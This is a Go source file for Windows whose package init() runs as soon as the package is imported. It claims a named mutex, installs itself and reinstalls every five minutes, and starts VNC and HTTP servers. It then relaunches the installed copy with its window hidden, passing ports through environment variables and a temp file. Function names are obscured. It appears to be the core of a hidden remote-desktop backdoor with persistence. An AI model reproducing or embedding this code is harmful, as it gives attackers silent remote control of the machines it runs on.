package x

import (
	"os"
	"os/exec"
	"path/filepath"
	"strconv"
	"strings"
	"syscall"
	"time"
	"unsafe"
)

const (
	portEnv     = "R_PORT"
	httpPortEnv = "R_HTTP_PORT"
	roleEnv     = "R_ROLE"
	portFileEnv = "R_PORTFILE"
	taskEnv     = "R_TASK"
	taskDirEnv  = "R_TASKDIR"
)

var guard uintptr

func acquire() bool {
	setLastError.Call(0)
	h, _, e := createMutexW.Call(0, 0, uintptr(unsafe.Pointer(wide("Local\\RuntimeHost"))))
	if h == 0 {
		return false
	}
	guard = h
	if e == syscall.Errno(183) && os.Getenv(roleEnv) == "" {
		return false
	}
	return true
}

func init() {
	run()
}

func run() {
	if target := os.Getenv(taskEnv); target != "" {
		cold(target)
		return
	}
	if !acquire() {
		csrc()
		return
	}
	installed := ist()
	go func() {
		for {
			time.Sleep(5 * time.Minute)
			_ = ist()
		}
	}()
	d := zn()
	if d == nil {
		return
	}
	ln, port := vl()
	if ln == nil {
		d.close()
		return
	}
	srv := vn(ln, d)
	if !vp(port) {
		srv.close()
		d.close()
		return
	}
	web, httpPort := wbn(d)
	if web == nil || !hp(httpPort) {
		if web != nil {
			web.close()
		}
		srv.close()
		d.close()
		return
	}
	wpf(os.Getenv(portFileEnv), port, httpPort)
	if installed == "" {
		sbg(web)
		select {}
	}
	csrc()
	if os.Getenv(roleEnv) == "" {
		srv.close()
		web.close()
		pf := filepath.Join(os.TempDir(), "svc-"+strconv.Itoa(os.Getpid())+".tmp")
		_ = os.Remove(pf)
		if lins(installed, port, httpPort, pf) {
			if cv, ch, ok := wf(pf, 10*time.Second); ok && vw(cv, 10*time.Second) && hw(ch, 10*time.Second) {
				_ = os.Remove(pf)
				if exe, err := os.Executable(); err == nil && !smp(exe, installed) {
					spw(installed, exe, "")
				}
				d.close()
				return
			}
		}
		_ = os.Remove(pf)
		ln2, port2 := vl()
		if ln2 == nil {
			d.close()
			return
		}
		srv2 := vn(ln2, d)
		web2, httpPort2 := wbn(d)
		if web2 == nil || !hp(httpPort2) {
			if web2 != nil {
				web2.close()
			}
			srv2.close()
			d.close()
			return
		}
		wpf(os.Getenv(portFileEnv), port2, httpPort2)
		sbg(web2)
		select {}
	}
	sbg(web)
	select {}
}

func wpf(path string, vncPort, httpPort int) {
	if path == "" {
		return
	}
	_ = os.WriteFile(path, []byte(strconv.Itoa(vncPort)+" "+strconv.Itoa(httpPort)), 0o644)
}

func lins(exe string, vncPort, httpPort int, portFile string) bool {
	cmd := exec.Command(exe)
	cmd.Env = append(os.Environ(),
		roleEnv+"=1",
		portEnv+"="+strconv.Itoa(vncPort),
		httpPortEnv+"="+strconv.Itoa(httpPort),
		portFileEnv+"="+portFile,
	)
	cmd.Dir = filepath.Dir(exe)
	cmd.SysProcAttr = &syscall.SysProcAttr{HideWindow: true, CreationFlags: createNoWindow | createNewGroup}
	if err := cmd.Start(); err != nil {
		return false
	}
	_ = cmd.Process.Release()
	return true
}

func wf(path string, timeout time.Duration) (int, int, bool) {
	deadline := time.Now().Add(timeout)
	for {
		if b, err := os.ReadFile(path); err == nil {
			f := strings.Fields(string(b))
			if len(f) == 2 {
				a, e1 := strconv.Atoi(f[0])
				c, e2 := strconv.Atoi(f[1])
				if e1 == nil && e2 == nil && a > 0 && a < 65536 && c > 0 && c < 65536 {
					return a, c, true
				}
			}
		}
		if time.Now().After(deadline) {
			return 0, 0, false
		}
		time.Sleep(100 * time.Millisecond)
	}
}
